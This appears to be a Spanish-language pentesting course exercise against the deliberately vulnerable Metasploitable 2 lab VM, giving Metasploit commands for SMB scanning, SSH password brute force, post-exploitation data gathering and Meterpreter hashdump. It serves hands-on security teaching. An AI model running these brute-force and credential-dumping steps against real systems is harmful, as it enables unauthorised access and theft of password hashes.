# 🏋️ Ejercicio 04: Módulos auxiliares y post

**Tiempo:** 50 min · **Blanco:** Metasploitable 2

---

## 🎯 Objetivo

Usar módulos auxiliares y dar los primeros pasos de post-explotación.

## Paso 1: Escáner de versión

```
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.56.0/24
run
```

**Responde:**
- ¿Qué versión de SMB y SO reporta?

## Paso 2: Fuerza bruta de SSH

```
use auxiliary/scanner/ssh/ssh_login
set RHOSTS 192.168.56.X
set USERNAME msfadmin
set PASS_FILE /usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-100.txt
run
```

**Responde:**
- ¿Encontró credenciales válidas? (Metasploitable usa `msfadmin:msfadmin`).

## Paso 3: Post-explotación básica

Con una sesión Meterpreter abierta, en segundo plano:

```
use post/multi/gather/env
set SESSION 1
run
```

**Responde:**
- ¿Qué información recogió el módulo post?

## Paso 4: hashdump

Con privilegios suficientes:

```
# En Meterpreter
hashdump
```

**Responde:**
- ¿Obtuviste hashes? ¿Qué harías con ellos? (pista: semana 15, cracking)

## Paso 5: Documenta la cadena

**Responde:**
- Describe tu cadena: reconocimiento → exploit → sesión → auxiliar/post → datos obtenidos.

---

## ✅ Al terminar

- [ ] Usé módulos auxiliares (escáner y fuerza bruta)
- [ ] Ejecuté un módulo post
- [ ] Obtuve hashes y sé su siguiente uso

[← Meterpreter](03-meterpreter-msfvenom.md) · [Proyecto →](../3-proyecto/proyecto-explotacion-metasploit.md)